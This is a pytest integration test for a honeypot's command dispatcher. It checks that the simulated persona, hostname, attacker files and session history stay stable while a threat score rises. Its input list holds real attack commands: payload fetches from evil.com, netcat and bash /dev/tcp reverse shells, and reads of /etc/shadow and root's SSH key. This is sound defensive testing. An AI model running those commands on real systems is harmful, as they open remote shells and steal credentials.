"""Integration test: persona stability through HoneypotCommandDispatcher.

P1 removed runtime persona switching. This test drives the dispatcher the same
way cowrie_hook.py does and verifies:
  - the threat score still rises through a realistic recon sequence
  - the persona (and hostname) NEVER changes, even when the score crosses the
    old 51/81 escalation thresholds and dangerous patterns fire
  - attacker-created files persist across a long session (overlay preserved)
  - ls output stays additive-only across the session
  - session_id and command history are preserved
"""
from __future__ import annotations

from pathlib import Path

import pytest

from honeypot.cowrie_hook import HoneypotCommandDispatcher, create_dispatcher
from event_logging.session_logger import SessionLogger


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

_LOG_DIR = Path(__file__).resolve().parent.parent / "event_logging" / "logs"

# Commands that, before P1, would have driven the score past the 51/81
# escalation thresholds and triggered a persona switch.
_HEAVY_ESCALATION = [
    "whoami", "uname -a", "id",
    "cat /etc/passwd", "cat /etc/shadow",
    "ps aux", "netstat -tulpn",
    "cat /etc/sudoers", "sudo -l",
    "find / -perm -4000", "wget http://evil.com/shell",
    "curl http://evil.com/payload", "nc -e /bin/sh 1.2.3.4 4444",
    "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
    "cat /root/.ssh/id_rsa", "ssh root@10.0.0.1",
    "nmap -sV 10.0.0.0/24",
]


@pytest.fixture(autouse=True)
def _disable_profile_mode(monkeypatch):
    """Ensure tests in this file always use the standard generic_linux persona."""
    monkeypatch.delenv("HONEYPOT_PROFILE", raising=False)


def _make_dispatcher(persona: str = "generic_linux") -> HoneypotCommandDispatcher:
    logger = SessionLogger(
        log_dir=str(_LOG_DIR),
        logger_name=f"test_live_path_{id(object())}",
    )
    return create_dispatcher(
        attacker_ip="192.0.2.99",
        attacker_port=44444,
        persona_name=persona,
        session_logger=logger,
    )


def _run(disp: HoneypotCommandDispatcher, cmd: str) -> str:
    """Run a command through the dispatcher, return the response text."""
    response, _source = disp.dispatch(cmd)
    return response


def _ls_names(disp: HoneypotCommandDispatcher, path: str) -> set[str]:
    """Return the set of entry names from `ls <path>`."""
    output = _run(disp, f"ls {path}")
    return set(output.split()) if output.strip() else set()


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------

class TestPersonaStableLivePath:
    """End-to-end: the persona is fixed for the whole session (P1)."""

    def test_threat_score_rises_through_recon(self) -> None:
        """A realistic recon sequence must still raise the threat score."""
        d = _make_dispatcher()

        _run(d, "whoami")
        assert d.session.threat_score >= 1

        _run(d, "uname -a")
        _run(d, "id")
        _run(d, "cat /etc/passwd")
        _run(d, "ps aux")
        _run(d, "netstat -tulpn")

        assert d.session.threat_score >= 10, (
            f"After basic recon the score should be meaningful, got {d.session.threat_score}"
        )

    def test_persona_never_changes_past_threshold(self) -> None:
        """Crossing the old 51/81 thresholds must NOT change the persona."""
        d = _make_dispatcher()
        start_persona = d.persona_name
        start_hostname = d.fakefs.hostname

        for cmd in _HEAVY_ESCALATION:
            _run(d, cmd)
            assert d.persona_name == start_persona, (
                f"Persona changed to {d.persona_name} after {cmd!r} "
                f"(score {d.session.threat_score}); P1 forbids switching"
            )
            assert d.fakefs.hostname == start_hostname, (
                f"Hostname changed to {d.fakefs.hostname} after {cmd!r}"
            )

        assert d.session.threat_score >= 51, (
            "Sanity: this sequence should still push the score past the old "
            f"threshold, got {d.session.threat_score}"
        )

    def test_persona_stable_across_50_commands(self) -> None:
        """~50 mixed commands, persona and hostname must be byte-identical."""
        d = _make_dispatcher()
        start_persona = d.persona_name
        start_hostname = d.fakefs.hostname

        filler = ["ls", "pwd", "date", "uptime", "hostname", "ls /home",
                  "ls /var", "cd /tmp", "cd /", "env"]
        pool = _HEAVY_ESCALATION + filler
        commands = [pool[i % len(pool)] for i in range(50)]
        assert len(commands) == 50

        for cmd in commands:
            _run(d, cmd)

        assert d.persona_name == start_persona
        assert d.fakefs.hostname == start_hostname
        # `hostname` command output must also still match the fixed identity.
        assert _run(d, "hostname").strip() == start_hostname

    def test_attacker_file_persists_across_session(self) -> None:
        """A file created early must still be visible after a long session."""
        d = _make_dispatcher()

        _run(d, "touch /tmp/notes.txt")
        pre_ls = _ls_names(d, "/tmp")
        assert "notes.txt" in pre_ls, (
            f"touch should create notes.txt in /tmp, got: {pre_ls}"
        )

        for cmd in _HEAVY_ESCALATION:
            _run(d, cmd)
        for cmd in ["ls", "pwd", "date", "uptime", "hostname", "ls /home", "ls /var"]:
            _run(d, cmd)

        post_ls = _ls_names(d, "/tmp")
        assert "notes.txt" in post_ls, (
            f"notes.txt must survive the session, got: {post_ls}"
        )

        cat_output = _run(d, "cat /tmp/notes.txt")
        assert cat_output is not None  # no FileNotFoundError

    def test_ls_additive_only(self) -> None:
        """Nothing visible in ls early on may vanish later in the session."""
        d = _make_dispatcher()

        pre_home = _ls_names(d, "/home")
        pre_root = _ls_names(d, "/")

        for cmd in _HEAVY_ESCALATION:
            _run(d, cmd)
        for cmd in ["ls", "pwd", "date", "uptime", "hostname", "ls /home", "ls /var"]:
            _run(d, cmd)

        post_home = _ls_names(d, "/home")
        post_root = _ls_names(d, "/")

        assert not (pre_home - post_home), (
            f"Entries vanished from /home: {pre_home - post_home}"
        )
        assert not (pre_root - post_root), (
            f"Entries vanished from /: {pre_root - post_root}"
        )

    def test_session_state_preserved(self) -> None:
        """Command history and session_id must not reset during the session."""
        d = _make_dispatcher()
        original_session_id = d.session_id

        _run(d, "whoami")
        history_len_1 = len(d.session.command_history)

        for cmd in _HEAVY_ESCALATION:
            _run(d, cmd)

        assert d.session_id == original_session_id, (
            "Session ID must not change during the session"
        )
        assert len(d.session.command_history) > history_len_1, (
            "Command history must keep growing"
        )

    def test_session_persona_field_matches_dispatcher(self) -> None:
        """Dispatcher keeps session.active_persona in sync with the fixed persona."""
        d = _make_dispatcher()

        for cmd in _HEAVY_ESCALATION:
            _run(d, cmd)

        assert d.session.active_persona == d.persona_name == "generic_linux"
